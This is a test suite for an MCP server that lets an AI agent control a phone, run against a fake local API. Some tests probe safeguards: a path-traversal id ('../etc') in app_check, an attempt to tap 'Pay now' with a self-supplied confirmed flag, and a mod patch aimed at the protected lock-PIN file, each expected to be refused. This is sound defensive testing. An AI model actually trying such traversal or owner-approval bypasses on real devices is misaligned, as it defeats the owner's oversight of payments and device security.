// Checks for the MCP server shell/mcp/phone-tools.mjs.
// Run: node phone-seed/shell/test/phone-tools.test.mjs
//   Default: on any machine, against a fake shell API started here (schemas, tools/list, the MCP handshake,
//   each tool's request mapping, error paths, the lock screen).
//   PHONE_TOOLS_LIVE=1 (on the phone): spawn the server against the real API, call read tools only, print latency.

import assert from "node:assert/strict";
import http from "node:http";
import path from "node:path";
import { spawn } from "node:child_process";
import { fileURLToPath } from "node:url";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const SERVER = path.join(HERE, "../mcp/phone-tools.mjs");
const LIVE = process.env.PHONE_TOOLS_LIVE === "1";
process.env.PHONE_TOOLS_ROLE = "voice";   // the module's own checks see every tool; the role test below spawns one without it
const T = await import(SERVER);

// The voice role marks other people's text (board #139 item 2); the mapping tests compare the text itself.
const unmark = (v) => (typeof v === "string" ? v.replace(T.UNTRUSTED_OPEN + "\n", "").replace("\n" + T.UNTRUSTED_CLOSE, "")
  : Array.isArray(v) ? v.map(unmark) : v && typeof v === "object" ? Object.fromEntries(Object.entries(v).map(([k, x]) => [k, unmark(x)])) : v);

let passed = 0, failed = 0;
async function test(name, fn) {
  try { await fn(); passed++; console.log(`ok   ${name}`); }
  catch (e) { failed++; console.log(`FAIL ${name}\n     ${String(e.message).split("\n").slice(0, process.env.LONG ? 30 : 3).join("\n     ")}`); }
}

// ---- MCP client over the child's stdio -------------------------------------------------------
function client(api, role = "voice") {
  const child = spawn(process.execPath, [SERVER], { env: { ...process.env, ...(api ? { PHONE_API: api } : {}), ...(role ? { PHONE_TOOLS_ROLE: role } : { PHONE_TOOLS_ROLE: "" }) }, stdio: ["pipe", "pipe", "pipe"] });
  const waiting = new Map(), stray = [];
  let buf = "", nextId = 1;
  child.stdout.setEncoding("utf8");
  child.stdout.on("data", (c) => {
    buf += c;
    let i;
    while ((i = buf.indexOf("\n")) >= 0) {
      const line = buf.slice(0, i); buf = buf.slice(i + 1);
      const m = JSON.parse(line);
      const w = !Array.isArray(m) && waiting.get(m.id);
      if (w) { waiting.delete(m.id); w(m); } else stray.push(m);
    }
  });
  child.stderr.resume();
  const send = (o) => child.stdin.write((typeof o === "string" ? o : JSON.stringify(o)) + "\n");
  const rpc = (method, params) => new Promise((res, rej) => {
    const id = nextId++;
    const t = setTimeout(() => { waiting.delete(id); rej(new Error(`no answer to ${method}`)); }, 20000);
    waiting.set(id, (m) => { clearTimeout(t); res(m); });
    send({ jsonrpc: "2.0", id, method, ...(params ? { params } : {}) });
  });
  const call = async (name, args) => {
    const m = await rpc("tools/call", { name, arguments: args });
    if (m.error) return { rpcError: m.error };
    const text = JSON.parse(m.result.content[0].text);
    assert.deepEqual(text, m.result.structuredContent, "text block and structuredContent must agree");
    assert.equal(m.result.isError, text.ok === false);
    return unmark(text);
  };
  const nextStray = () => new Promise((res) => { const tick = () => (stray.length ? res(stray.shift()) : setTimeout(tick, 10)); tick(); });
  return { child, send, rpc, call, nextStray, close: () => child.stdin.end() };
}

async function handshake(c, version = "2025-06-18") {
  const init = await c.rpc("initialize", { protocolVersion: version, capabilities: {}, clientInfo: { name: "test", version: "1" } });
  c.send({ jsonrpc: "2.0", method: "notifications/initialized" });
  return init;
}

const NAMES = ["device_status", "list_apps", "running_apps", "notifications", "alarms_and_timers", "weather", "now", "get_location", "lookup_place",
  "set_toggle", "set_level", "open_app", "timer_set", "timer_cancel", "alarm_set", "notes", "media", "screenshot", "app_check",
  "screen_read", "screen_look", "tap", "tap_sequence", "type_text", "scroll", "swipe", "navigate", "open_url",
  "mod_list", "mod_save", "mod_toggle",
  "phone_task", "task_status", "undo_last_change"];

if (LIVE) await live(); else await offline();

console.log(`\n${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);

// ================================================================================================
async function offline() {
  // ---- pure parts ----
  await test("validate: types, enums, ranges, patterns, required, unknown keys, anyOf", () => {
    const s = { type: "object", additionalProperties: false, required: ["n"], properties: {
      n: { type: "integer", minimum: 0, maximum: 10 }, e: { type: "string", enum: ["a", "b"] }, p: { type: "string", pattern: "^\\d\\d:\\d\\d$" },
      l: { type: "array", items: { type: "string" }, uniqueItems: true, maxItems: 2 } } };
    assert.equal(T.validate(s, { n: 3 }), null);
    assert.match(T.validate(s, {}), /arguments.n is required/);
    assert.match(T.validate(s, { n: 3.5 }), /must be integer/);
    assert.match(T.validate(s, { n: 11 }), /at most 10/);
    assert.match(T.validate(s, { n: 1, e: "c" }), /one of "a", "b"/);
    assert.match(T.validate(s, { n: 1, p: "7:00" }), /must match/);
    assert.match(T.validate(s, { n: 1, l: ["x", "x"] }), /not repeat/);
    assert.match(T.validate(s, { n: 1, l: ["x", 2] }), /l\[1\] must be string/);
    assert.match(T.validate(s, { n: 1, zz: 1 }), /zz is not a known parameter/);
    assert.match(T.validate(s, []), /must be object, got array/);
    const any = { type: "object", properties: { a: { type: "string" }, b: { type: "string" } }, anyOf: [{ required: ["a"] }, { required: ["b"] }], anyOfMessage: "give a or b" };
    assert.equal(T.validate(any, { b: "x" }), null);
    assert.equal(T.validate(any, {}), "give a or b");
  });

  await test("tools/list shape: every tool named as agreed, typed schemas, annotations, tier", () => {
    const list = T.toolList(true);
    assert.deepEqual(list.map((t) => t.name), NAMES);
    for (const t of list) {
      assert.equal(t.inputSchema.type, "object", t.name);
      assert.equal(t.inputSchema.additionalProperties, false, t.name);
      assert.ok(t.description.length > 40, t.name);
      assert.ok(t.title && t.outputSchema && t.outputSchema.required.includes("ok"), t.name);
      for (const k of ["readOnlyHint", "destructiveHint", "idempotentHint"]) assert.equal(typeof t.annotations[k], "boolean", `${t.name} ${k}`);
      assert.ok(["read", "act", "modify"].includes(t._meta["phone/tier"]), t.name);
      assert.ok(!JSON.stringify(t.inputSchema).includes("anyOfMessage"), t.name);
    }
    const tier = Object.fromEntries(list.map((t) => [t.name, t._meta["phone/tier"]]));
    assert.equal(tier.device_status, "read"); assert.equal(tier.open_app, "act"); assert.equal(tier.phone_task, "modify");
    assert.equal(list.find((t) => t.name === "weather").annotations.readOnlyHint, true);
    assert.equal(list.find((t) => t.name === "undo_last_change").annotations.destructiveHint, true);
    const old = T.toolList(false);
    assert.ok(old.every((t) => !t.outputSchema && !t.title));
  });

  await test("app matching: exact, prefix, word prefix, initials, substring, own app before desktop app", () => {
    const apps = [{ id: "maps", name: "Maps", kind: "web" }, { id: "desktop:org.gnome.Maps", name: "Maps", kind: "native" },
      { id: "camera", name: "Camera", kind: "web" }, { id: "desktop:org.gnome.TextEditor", name: "Text Editor", kind: "native" },
      { id: "yt-music", name: "YT Music", kind: "webapp" }, { id: "builtin:settings", name: "Settings", kind: "builtin" }];
    assert.equal(T.rankApps(apps, "maps")[0].id, "maps");
    assert.equal(T.rankApps(apps, "the camera app")[0].id, "camera");
    assert.equal(T.rankApps(apps, "cam")[0].score, 80);
    assert.equal(T.rankApps(apps, "editor")[0].id, "desktop:org.gnome.TextEditor");
    assert.equal(T.rankApps(apps, "te")[0].id, "desktop:org.gnome.TextEditor");
    assert.equal(T.rankApps(apps, "music")[0].id, "yt-music");
    assert.equal(T.rankApps(apps, "xyz").length, 0);
  });

  await test("alarm helpers: day names and groups, next ring", () => {
    assert.deepEqual(T.dayNumbers(["monday", "weekends"]), [0, 1, 6]);
    assert.deepEqual(T.dayNumbers(["weekdays"]), [1, 2, 3, 4, 5]);
    const now = new Date(2026, 9, 21, 23, 0).getTime();            // Wednesday 23:00 local
    assert.equal(new Date(T.nextRing({ on: true, time: "07:00", days: [4] }, now)).getDate(), 22);
    assert.equal(new Date(T.nextRing({ on: true, time: "23:30", days: [3] }, now)).getDate(), 21);
    assert.equal(new Date(T.nextRing({ on: true, time: "22:00", days: [3] }, now)).getDate(), 28);
    assert.equal(T.nextRing({ on: false, time: "07:00", days: [] }, now), null);
  });

  // ---- fake shell API ----
  const st = { locked: false, task: false, reqs: [], gate: [], gateAnswer: null, timers: [], alarms: [], media: { app: "Spotify", playing: true, title: "Song", artist: "Band", player: "spotify" } };
  const routes = {
    "GET /api/device": (q) => ({ ok: true, sections: (q.get("sections") || "all").split(","), apps: { foreground: "Camera", onHomeScreen: false, windows: [{ name: "Camera" }], background: [] }, memory: { availableMB: 4000, totalMB: 7000 } }),
    "GET /api/device/weather": (q) => ({ ok: true, place: { name: q.get("place") }, days: [{ date: "2026-10-22" }], askedDay: q.get("day") }),
    "GET /api/location/here": () => (st.noPos ? { ok: true, here: null } : { ok: true, here: { lat: 12.34, lon: 56.78, accuracy_m: 14, source: "gps", ageS: 40, name: "Testville", region: "Testland",
      approx: false, locationOff: !!st.locOff, locating: null } }),
    "POST /api/location/fix": (q, b) => ({ ok: true, fix: st.noFix ? null : { lat: 12.34, lon: 56.78, ageS: 0 }, source: "gps", asked: b }),
    "GET /api/location/lookup": (q) => (q.get("q") === "nowhere" ? { ok: false, error: 'no town or city called "nowhere" was found' }
      : { ok: true, place: { name: q.get("q") || "Reversed", latitude: 1, longitude: 2 }, distanceKm: 3.2, bearing: "north" }),
    "GET /api/apps": () => [{ id: "camera", name: "Camera", kind: "web" }, { id: "maps", name: "Maps", kind: "web" },
      { id: "desktop:org.gnome.Maps", name: "Maps", kind: "native" }, { id: "x", name: "X", kind: "webapp", type: "webapp" },
      { id: "desktop:org.gnome.Calculator", name: "Calculator", kind: "native" }, { id: "desktop:org.gnome.Calendar", name: "Calendar", kind: "native" }],
    "POST /api/navigate": () => (st.locked ? [423, { ok: false, code: "locked", error: "locked" }] : { ok: true }),
    "POST /api/open": () => (st.locked ? [423, { ok: false, code: "locked", error: "locked" }] : { ok: true }),
    "GET /api/notifications": () => ({ dnd: true, count: 2, unread: 1, items: [{ id: 1, app: "Old", summary: "a", body: "x", time: 1000, read: true },
      { id: 2, app: "New", summary: "b", body: "y".repeat(500), time: 2000, read: false }] }),
    "GET /api/alarms": () => ({ ok: true, alarms: st.alarms, timers: st.timers, ringing: null, now: Date.now() }),
    "POST /api/mods/patch": (q, b) => (b.files && b.files[0].path === "shell/lockpin.mjs" ? { ok: false, code: "refused-paths", error: "shell/lockpin.mjs is protected; this needs a stock change" }
      : { ok: true, mod: { id: "compact-shade", name: b.name, enabled: false, kind: "patch" }, files: (b.files || []).map((f) => f.path), needsOk: true, okLevel: 2 }),
    "POST /api/alarms/timer": (q, b) => { st.timers.push({ id: "t" + (st.timers.length + 1), label: b.label, duration: b.seconds * 1000, end: Date.now() + b.seconds * 1000 }); return routes["GET /api/alarms"](); },
    "POST /api/alarms/timer/cancel": (q, b) => { st.timers = st.timers.filter((t) => t.id !== b.id); return routes["GET /api/alarms"](); },
    "POST /api/alarms": (q, b) => { st.alarms.push({ id: "a" + (st.alarms.length + 1), time: b.time, days: b.days, label: b.label, on: true, at: b.days.length ? null : Date.now() + 3600e3 }); return routes["GET /api/alarms"](); },
    "GET /api/controls/media": () => ({ ok: true, media: st.media }),
    "POST /api/controls/media": () => ({ ok: true }),
    "POST /api/controls/volume": (q, b) => ({ ok: true, value: b.value }),
    "POST /api/brightness": (q, b) => ({ ok: true, value: Math.max(1, b.value) }),
    "POST /api/hud": () => ({ ok: true }),
    "POST /api/wifi/power": () => ({ ok: true }),
    "POST /api/notifications/dnd": () => ({ ok: true, dnd: true }),
    "POST /api/power": () => ({ ok: true, saver: true }),
    "POST /api/controls/flashlight": () => ({ ok: false, error: "no flashlight LED" }),
    "POST /api/screenshot": () => ({ ok: true }),
    "POST /api/apps/check": (q, b) => b.id === "nope" ? [404, { ok: false, error: "no web app with the id \"nope\"" }]
      : { id: b.id, ok: true, errors: 0, findings: [{ level: "warn", id: "render-console", msg: "console.warn: x" }],
        renders: [{ app: b.id, ok: true, screenshot: `/tmp/app-check-${b.id}.png`, text: "Tip Calculator Bill" }], image: b.image ? "iVBORw0KGgo=" : undefined },
    "GET /api/agent-use/screen": (q) => (st.locked ? [423, { ok: false, code: "locked", error: "locked" }]
      : { ok: true, snap: 4, source: "browser", app: "chrome-x", text: "[browser] chrome-x\ne1 textbox \"Search\" (540,200) [editable]",
        elements: [{ id: "e1" }], ...(q.get("shot") === "1" ? { shot: { data: "AAAA", mimeType: "image/jpeg" } } : {}) }),
    "POST /api/agent-use/act": (q, b) => (b.action === "tap" && /pay/i.test(b.text || "") && !b.confirmed
      ? { ok: false, code: "needs_owner", error: "risky" }
      : { ok: true, did: `${b.action} ok`, changed: "title \"a\" -> \"b\"", ...(st.leftAt && b.text === st.leftAt ? { left: true } : {}), screen: { snap: 5, text: "[browser] chrome-x" } }),
    "GET /api/changes": () => ({ turns: [{ id: "t1", changes: { root: 1, home: 2 }, undone: false, description: "first", created: new Date().toISOString() },
      { id: "t2", changes: { root: 0, home: 3 }, undone: false, description: "second", created: new Date(Date.now() - (st.oldTurn ? 3 * 3600e3 : 60e3)).toISOString() }, { id: "t3", changes: { root: 1, home: 0 }, undone: true },
      { id: "t4", changes: { root: 0, home: 0 }, undone: false }] }),
    "POST /api/undo": (q, b) => (b.turn === "t2" && st.conflict && !b.force ? { ok: false, error: "conflicts", conflicts: ["/home/user/phone/x"] } : { ok: true, reverted: 3 }),
    "POST /api/assistant/task": (q, b) => (st.task ? { ok: true, taskId: "task-1" } : null),
    "GET /api/notes/list": () => ({ ok: true, rev: 1, total: 1, notes: [{ id: "n1", title: "Groceries", preview: "milk", folder: "", tags: [], m: 1794200000000 }] }),
    "GET /api/assistant/task/task-1": () => (st.task ? { ok: true, taskId: "task-1", state: "running", steps: [{ tool: "edit" }] } : null),
  };
  const srv = http.createServer((req, res) => {
    let s = "";
    req.on("data", (c) => (s += c));
    req.on("end", () => {
      const u = new URL(req.url, "http://x");
      const body = s ? JSON.parse(s) : undefined;
      // the voice gate's own calls (board #139 item 2) are kept apart, so the mapping tests see only the tool's requests
      if (u.pathname === "/api/assistant/gate" || u.pathname === "/api/assistant/taint") {
        st.gate.push({ path: u.pathname, body });
        const g = u.pathname.endsWith("/taint") ? { ok: true } : (st.gateAnswer ? st.gateAnswer(body) : { ok: true, allow: true, by: "clean" });
        res.writeHead(200, { "content-type": "application/json" }); return res.end(JSON.stringify(g));
      }
      st.reqs.push({ method: req.method, path: u.pathname, query: u.search, body, ua: req.headers["user-agent"] });
      const fn = routes[`${req.method} ${u.pathname}`];
      let out = fn ? fn(u.searchParams, body) : null;
      let code = 200;
      if (Array.isArray(out) && typeof out[0] === "number") [code, out] = out;
      if (out === null) { res.writeHead(404); return res.end("not found"); }   // like the shell's static fallback
      res.writeHead(code, { "content-type": "application/json" });
      res.end(JSON.stringify(out));
    });
  });
  await new Promise((r) => srv.listen(0, "127.0.0.1", r));
  const api = `http://127.0.0.1:${srv.address().port}`;
  const c = client(api);
  const last = () => st.reqs[st.reqs.length - 1];
  const reqsSince = (n) => st.reqs.slice(n).map((r) => `${r.method} ${r.path}`);

  await test("handshake: initialize answers the protocol version, capabilities and server info", async () => {
    const m = await handshake(c);
    assert.equal(m.result.protocolVersion, "2025-06-18");
    assert.deepEqual(m.result.capabilities, { tools: { listChanged: false } });
    assert.equal(m.result.serverInfo.name, "phone-tools");
    assert.ok(m.result.instructions.includes("locked"));
  });

  await test("handshake: an older or unknown version is accepted or answered with ours", async () => {
    const c2 = client(api);
    const m = await handshake(c2, "2024-11-05");
    assert.equal(m.result.protocolVersion, "2024-11-05");
    const l = await c2.rpc("tools/list");
    assert.ok(l.result.tools.every((t) => !t.outputSchema));
    const r = await c2.rpc("tools/call", { name: "now", arguments: {} });
    assert.equal(r.result.structuredContent, undefined);
    c2.close();
    const c3 = client(api);
    assert.equal((await handshake(c3, "1999-01-01")).result.protocolVersion, "2025-06-18");
    c3.close();
  });

  await test("ping, unknown method, parse error, unknown tool, bad arguments type", async () => {
    assert.deepEqual((await c.rpc("ping")).result, {});
    assert.equal((await c.rpc("resources/list")).error.code, -32601);
    c.send("{not json");
    assert.equal((await c.nextStray()).error.code, -32700);
    assert.equal((await c.rpc("tools/call", { name: "reboot", arguments: {} })).error.code, -32602);
    assert.equal((await c.rpc("tools/call", { name: "now", arguments: [1] })).error.code, -32602);
  });

  await test("without the voice role, no phone_task or task_status: an agent at work does it itself", async () => {
    const cn = client(api, null);
    await handshake(cn);
    const names = (await cn.rpc("tools/list")).result.tools.map((x) => x.name);
    assert.ok(!names.includes("phone_task") && !names.includes("task_status"), names.join(" "));
    assert.ok(names.includes("device_status") && names.includes("undo_last_change"));
    const before = st.reqs.length;
    const r = await cn.rpc("tools/call", { name: "phone_task", arguments: { request: "build an app" } });
    assert.ok(r.error || r.result?.isError, "phone_task refused: " + JSON.stringify(r).slice(0, 200));
    assert.ok(!reqsSince(before).includes("POST /api/assistant/task"), "no task request");
    cn.close();
  });
  await test("tools/list over the wire matches the module", async () => {
    const m = await c.rpc("tools/list");
    assert.deepEqual(m.result.tools.map((t) => t.name), NAMES);
  });

  await test("device_status: GET /api/device with the sections asked", async () => {
    const r = await c.call("device_status", { sections: ["cpu", "battery"] });
    assert.equal(r.ok, true);
    assert.equal(last().path, "/api/device");
    assert.equal(last().query, "?sections=cpu,battery");
    assert.match(last().ua, /^phone-tools-mcp\//);
    await c.call("device_status", {});
    assert.equal(last().query, "");
    const bad = await c.call("device_status", { sections: ["gps"] });
    assert.equal(bad.ok, false);
    assert.match(bad.error, /invalid arguments: arguments.sections\[0\] must be one of/);
  });

  await test("list_apps: builtins plus /api/apps, ranked by query", async () => {
    const all = await c.call("list_apps", {});
    assert.ok(all.apps.some((a) => a.id === "builtin:settings") && all.apps.some((a) => a.id === "camera"));
    const q = await c.call("list_apps", { query: "cal" });
    assert.deepEqual(q.apps.slice(0, 2).map((a) => a.name).sort(), ["Calculator", "Calendar"]);
  });

  await test("running_apps: reads the apps and memory sections", async () => {
    const r = await c.call("running_apps", {});
    assert.equal(last().query, "?sections=apps,memory");
    assert.equal(r.foreground, "Camera");
    assert.equal(r.memory.availableMB, 4000);
  });

  await test("notifications: newest first, limited, body trimmed", async () => {
    const r = await c.call("notifications", { limit: 1 });
    assert.equal(r.items.length, 1);
    assert.equal(r.items[0].app, "New");
    assert.equal(r.items[0].body.length, 300);
    assert.equal(r.dnd, true);
    assert.equal((await c.call("notifications", { limit: 0 })).ok, false);
  });

  await test("weather: place and day go into the query", async () => {
    const r = await c.call("weather", { place: "Portland, Oregon", day: "tomorrow" });
    assert.equal(last().path, "/api/device/weather");
    assert.equal(new URLSearchParams(last().query).get("place"), "Portland, Oregon");
    assert.equal(r.askedDay, "tomorrow");
  });

  await test("get_location: reads here(), keeps the shape small, asks for a fresh fix only on request", async () => {
    const n = st.reqs.length;
    const r = await c.call("get_location", {});
    assert.deepEqual(reqsSince(n), ["GET /api/location/here"]);
    assert.equal(r.latitude, 12.34); assert.equal(r.longitude, 56.78);
    assert.equal(r.accuracyM, 14); assert.equal(r.source, "gps"); assert.equal(r.ageS, 40);
    assert.equal(r.town, "Testville"); assert.equal(r.approx, false); assert.equal(r.locationOff, false);
    assert.equal(r.gotFreshFix, undefined);
    const m = st.reqs.length;
    const f = await c.call("get_location", { fresh: true, waitSeconds: 7 });
    assert.deepEqual(reqsSince(m), ["POST /api/location/fix", "GET /api/location/here"]);
    assert.deepEqual(st.reqs[m].body, { maxAge: 60, wait: 7 });
    assert.equal(f.gotFreshFix, true);
    st.noFix = true;
    assert.equal((await c.call("get_location", { fresh: true })).gotFreshFix, false);
    st.noFix = false;
  });

  await test("get_location: Location off is passed on, no position and bad input are errors", async () => {
    st.locOff = true;
    assert.equal((await c.call("get_location", {})).locationOff, true);
    st.locOff = false; st.noPos = true;
    const none = await c.call("get_location", {});
    assert.equal(none.ok, false); assert.match(none.error, /does not know where/);
    st.noPos = false;
    assert.match((await c.call("get_location", { waitSeconds: 1 })).error, /at least 5/);
    assert.match((await c.call("get_location", { where: "x" })).error, /not a known parameter/);
  });

  await test("lookup_place: a name or a position goes into the query; one of them is required", async () => {
    const a = await c.call("lookup_place", { query: "Paris" });
    assert.equal(last().path, "/api/location/lookup");
    assert.equal(new URLSearchParams(last().query).get("q"), "Paris");
    assert.equal(a.distanceKm, 3.2); assert.equal(a.bearing, "north");
    await c.call("lookup_place", { latitude: 1.5, longitude: -2.5 });
    const q = new URLSearchParams(last().query);
    assert.equal(q.get("lat"), "1.5"); assert.equal(q.get("lon"), "-2.5");
    assert.match((await c.call("lookup_place", {})).error, /give query/);
    assert.match((await c.call("lookup_place", { latitude: 1 })).error, /give query/);
    assert.match((await c.call("lookup_place", { latitude: 91, longitude: 0 })).error, /at most 90/);
    const miss = await c.call("lookup_place", { query: "nowhere" });
    assert.equal(miss.ok, false); assert.match(miss.error, /nowhere/);
  });

  await test("now: local date, time and zone without the API", async () => {
    const n = st.reqs.length;
    const r = await c.call("now", {});
    assert.equal(st.reqs.length, n);
    assert.match(r.date, /^\d{4}-\d\d-\d\d$/);
    assert.match(r.time, /^\d\d:\d\d$/);
    assert.ok(r.timezone);
  });

  await test("set_toggle: each name maps to its route and body", async () => {
    await c.call("set_toggle", { name: "wifi", on: false });
    assert.deepEqual([last().path, last().body], ["/api/wifi/power", { on: false }]);
    await c.call("set_toggle", { name: "battery_saver", on: true });
    assert.deepEqual([last().path, last().body], ["/api/power", { saver: true }]);
    const r = await c.call("set_toggle", { name: "flashlight", on: true });
    assert.deepEqual(r, { ok: false, error: "no flashlight LED" });
    assert.equal((await c.call("set_toggle", { name: "airplane", on: true })).ok, false);
    assert.match((await c.call("set_toggle", { name: "wifi" })).error, /on is required/);
  });

  await test("set_level: volume and brightness routes, HUD shown", async () => {
    const n = st.reqs.length;
    const v = await c.call("set_level", { name: "volume", value: 30 });
    assert.deepEqual(v, { ok: true, name: "volume", value: 30 });
    const b = await c.call("set_level", { name: "brightness", value: 0 });
    assert.equal(b.value, 1);
    await new Promise((r) => setTimeout(r, 100));
    assert.deepEqual(reqsSince(n).filter((x) => !x.includes("hud")), ["POST /api/controls/volume", "POST /api/brightness"]);
    assert.ok(reqsSince(n).includes("POST /api/hud"));
  });

  await test("open_app: web app via navigate, desktop via open, builtin, ambiguity, unknown", async () => {
    let r = await c.call("open_app", { name: "camera" });
    assert.equal(r.ok, true);
    assert.deepEqual([last().path, last().body], ["/api/navigate", { view: "app", app: "camera" }]);
    r = await c.call("open_app", { name: "Maps" });
    assert.equal(r.app.id, "maps");
    assert.equal(r.screen, undefined);                     // no read unless asked (a plain "open the camera")
    r = await c.call("open_app", { name: "Maps", read: true });    // read:true: the screen comes with it (#102)
    assert.match(r.screen.text, /Search/);
    assert.equal(last().path, "/api/agent-use/screen");
    r = await c.call("open_app", { id: "desktop:org.gnome.Maps" });
    assert.deepEqual([last().path, last().body], ["/api/open", { desktop: "org.gnome.Maps" }]);
    r = await c.call("open_app", { name: "x" });
    assert.deepEqual([last().path, last().body], ["/api/open", { app: "x" }]);
    r = await c.call("open_app", { name: "settings" });
    assert.deepEqual([last().path, last().body], ["/api/navigate", { view: "settings" }]);
    r = await c.call("open_app", { name: "browser" });
    assert.deepEqual([last().path, last().body], ["/api/open", { target: "browser" }]);
    r = await c.call("open_app", { name: "cal" });
    assert.equal(r.ok, false);
    assert.ok(r.candidates.length >= 2);
    r = await c.call("open_app", { name: "zzzz" });
    assert.match(r.error, /no app matches/);
    r = await c.call("open_app", {});
    assert.match(r.error, /give name or id/);
  });

  await test("lock screen: a 423 comes back as locked with a clear message", async () => {
    st.locked = true;
    const r = await c.call("open_app", { name: "camera" });
    st.locked = false;
    assert.equal(r.ok, false);
    assert.equal(r.locked, true);
    assert.match(r.error, /locked/);
  });

  await test("timers: set returns the new timer, cancel picks the only one or asks", async () => {
    const t = await c.call("timer_set", { seconds: 90, label: "Tea" });
    assert.deepEqual(last().body, { seconds: 90, label: "Tea" });
    assert.equal(t.timer.label, "Tea");
    assert.equal(t.timer.state, "running");
    assert.ok(t.timer.remainingSec >= 89);
    await c.call("timer_set", { seconds: 60 });
    let r = await c.call("timer_cancel", {});
    assert.equal(r.ok, false);
    assert.equal(r.timers.length, 2);
    r = await c.call("timer_cancel", { id: "t1" });
    assert.deepEqual(last().body, { id: "t1" });
    r = await c.call("timer_cancel", {});
    assert.equal(r.cancelled.id, "t2");
    assert.equal((await c.call("timer_cancel", {})).error, "no timer is set");
    assert.equal((await c.call("timer_set", { seconds: 0 })).ok, false);
  });

  await test("alarm_set: time, day names to numbers, the new alarm with its next ring", async () => {
    const r = await c.call("alarm_set", { time: "06:30", days: ["weekdays"], label: "Work" });
    assert.deepEqual(last().body, { time: "06:30", days: [1, 2, 3, 4, 5], label: "Work", on: true });
    assert.equal(r.alarm.id, "a1");
    assert.deepEqual(r.alarm.days, ["monday", "tuesday", "wednesday", "thursday", "friday"]);
    assert.ok(r.alarm.nextRing);
    assert.match((await c.call("alarm_set", { time: "6:30" })).error, /must match/);
    const list = await c.call("alarms_and_timers", {});
    assert.equal(list.alarms.length, 1);
  });

  await test("mod_save with files: a patch mod through /api/mods/patch, saved off with needsOk; refused paths and mixing kinds", async () => {
    const r = await c.call("mod_save", { name: "Compact shade", files: [{ path: "shell/ui/overlay.js", changed: "const shade = 2;\n" }] });
    assert.deepEqual(last().body, { name: "Compact shade", files: [{ path: "shell/ui/overlay.js", changed: "const shade = 2;\n" }] });
    assert.equal(last().path, "/api/mods/patch");
    assert.equal(r.ok, true);
    assert.equal(r.needsOk, true);
    assert.deepEqual(r.files, ["shell/ui/overlay.js"]);
    assert.match((await c.call("mod_save", { name: "Pin", files: [{ path: "shell/lockpin.mjs", changed: "x" }] })).error, /stock change/);
    assert.match((await c.call("mod_save", { name: "Both", css: "a{}", diff: "--- a/x" })).error, /patch alone/);
  });

  await test("media: pause when playing, play is a no-op when playing, next", async () => {
    let n = st.reqs.length;
    let r = await c.call("media", { action: "play" });
    assert.equal(r.changed, false);
    assert.deepEqual(reqsSince(n), ["GET /api/controls/media"]);
    r = await c.call("media", { action: "pause" });
    assert.deepEqual(last().body, { action: "play-pause" });
    assert.equal(r.player.playing, false);
    await c.call("media", { action: "next" });
    assert.deepEqual(last().body, { action: "next" });
    st.media = null;
    assert.equal((await c.call("media", { action: "toggle" })).error, "no media player is running");
  });

  await test("screenshot: POST /api/screenshot", async () => {
    const r = await c.call("screenshot", {});
    assert.equal(r.ok, true);
    assert.equal(last().path, "/api/screenshot");
  });

  await test("app_check: POST /api/apps/check with the image, says to finish when it passes", async () => {
    const r = await c.call("app_check", { id: "tip-calculator" });
    assert.equal(r.ok, true);
    assert.deepEqual(last().body, { id: "tip-calculator", image: true });
    assert.equal(r.passed, true);
    assert.equal(r.screenshot, "/tmp/app-check-tip-calculator.png");
    assert.match(r.text, /Tip Calculator/);
    assert.deepEqual(r.findings, ["warn render-console: console.warn: x"]);
    assert.match(r.next, /finish/);
    assert.equal(r._image, undefined);   // the picture goes as an image block, not inside the JSON
    const bad = await c.call("app_check", { id: "nope" });
    assert.equal(bad.ok, false);
    assert.match(bad.error, /nope/);
    assert.equal((await c.call("app_check", { id: "../etc" })).ok, false);
  });

  await test("phone use: screen_read drops the raw element list, keeps the text", async () => {
    const r = await c.call("screen_read", {});
    assert.equal(r.ok, true);
    assert.equal(r.snap, 4);
    assert.equal(r.count, 1);
    assert.equal(r.elements, undefined);
    assert.match(r.text, /e1 textbox "Search"/);
  });
  await test("phone use: screen_look sends the picture as an image block, not inside the JSON", async () => {
    const m = await c.rpc("tools/call", { name: "screen_look", arguments: {} });
    assert.equal(m.result.content.length, 2);
    assert.deepEqual(m.result.content[1], { type: "image", data: "AAAA", mimeType: "image/jpeg" });
    assert.ok(!m.result.content[0].text.includes("AAAA"));
    assert.equal(last().query, "?shot=1");
  });
  await test("phone use: tap_sequence taps each key quickly, the last one settles fully; stops at a changed app (#102)", async () => {
    const n0 = st.reqs.length;
    let r = await c.call("tap_sequence", { taps: ["3", "7", "Multiply", "e4_9"] });
    const acts = st.reqs.slice(n0).filter((q) => q.path === "/api/agent-use/act").map((q) => q.body);
    assert.deepEqual(acts.map((b) => b.text || b.id), ["3", "7", "Multiply", "e4_9"]);
    assert.deepEqual(acts.map((b) => !!b.quick), [true, true, true, false]);
    assert.equal(r.done, 4);
    st.leftAt = "7";
    const n1 = st.reqs.length;
    r = await c.call("tap_sequence", { taps: ["3", "7", "9"] });
    assert.equal(r.done, 2);
    assert.match(r.note, /changed/);
    assert.equal(st.reqs.slice(n1).filter((q) => q.path === "/api/agent-use/act").length, 2);
    st.leftAt = null;
    r = await c.call("tap_sequence", { taps: ["3"] });
    assert.equal(r.ok, false);
  });
  await test("phone use: tap by id, text or point; long press; risky tap answers needs_owner", async () => {
    let r = await c.call("tap", { id: "e4_3" });
    assert.equal(r.ok, true);
    assert.equal(last().path, "/api/agent-use/act");
    assert.deepEqual({ action: last().body.action, id: last().body.id, title: last().body.title }, { action: "tap", id: "e4_3", title: "Assistant" });
    r = await c.call("tap", { x: 10, y: 20, long: true });
    assert.equal(last().body.action, "long_press");
    r = await c.call("tap", {});
    assert.equal(r.ok, false);
    assert.match(r.error, /give id, text, or x and y/);
    r = await c.call("tap", { id: "7" });
    assert.equal(r.ok, false);
    r = await c.call("tap", { text: "Pay now" });
    assert.deepEqual({ ok: r.ok, code: r.code }, { ok: false, code: "needs_owner" });
    r = await c.call("tap", { text: "Pay now", confirmed: true });      // no way for the model to vouch for the owner
    assert.equal(r.ok, false);
    assert.match(r.error, /confirmed is not a known parameter/);
  });
  await test("phone use: type_text, scroll, swipe, navigate map to one act call each", async () => {
    await c.call("type_text", { value: "lofi", field: "Search", submit: true });
    assert.deepEqual([last().body.action, last().body.value, last().body.text, last().body.submit], ["type", "lofi", "Search", true]);
    await c.call("scroll", { dir: "down", amount: 0.3 });
    assert.deepEqual([last().body.action, last().body.dir, last().body.amount], ["scroll", "down", 0.3]);
    await c.call("swipe", { x1: 1, y1: 2, x2: 3, y2: 4 });
